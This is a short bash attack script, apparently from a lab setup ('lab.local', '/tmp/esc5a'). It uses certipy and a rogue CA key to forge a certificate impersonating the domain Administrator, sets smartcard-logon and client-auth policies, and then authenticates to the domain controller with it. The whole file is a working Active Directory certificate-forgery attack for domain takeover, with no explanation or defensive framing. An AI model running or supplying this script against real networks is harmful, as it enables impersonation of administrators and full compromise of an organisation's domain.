#!/usr/bin/env bash
set -u
export PATH=$HOME/.local/bin:$PATH
cd /tmp/esc5a || exit 1
DC=10.0.0.10
ts() { date '+%H:%M:%S'; }
echo "[$(ts)] forge with explicit application policies + template"
certipy forge -ca-pfx rogue.pfx \
  -upn 'administrator@lab.local' -sid 'S-1-5-21-1111111111-2222222222-3333333333-500' \
  -subject 'CN=Administrator,CN=Users,DC=lab,DC=local' \
  -application-policies '1.3.6.1.4.1.311.20.2.2' '1.3.6.1.5.5.7.3.2' \
  -template /tmp/esc4/minimal-admin.pfx \
  -crl 'ldap:///' -validity-period 365 -out admin_forged2.pfx 2>&1 | tail -4
openssl pkcs12 -in admin_forged2.pfx -passin pass: -clcerts -nokeys -out f2.crt 2>/dev/null
openssl x509 -in f2.crt -noout -subject -issuer
openssl x509 -in f2.crt -noout -text | grep -E "Extended Key Usage|1\.3\.6\.1" -A2 | head -8
echo "[$(ts)] authenticate"
certipy auth -pfx admin_forged2.pfx -dc-ip $DC -ns $DC 2>&1 | tail -10
echo "[$(ts)] done"
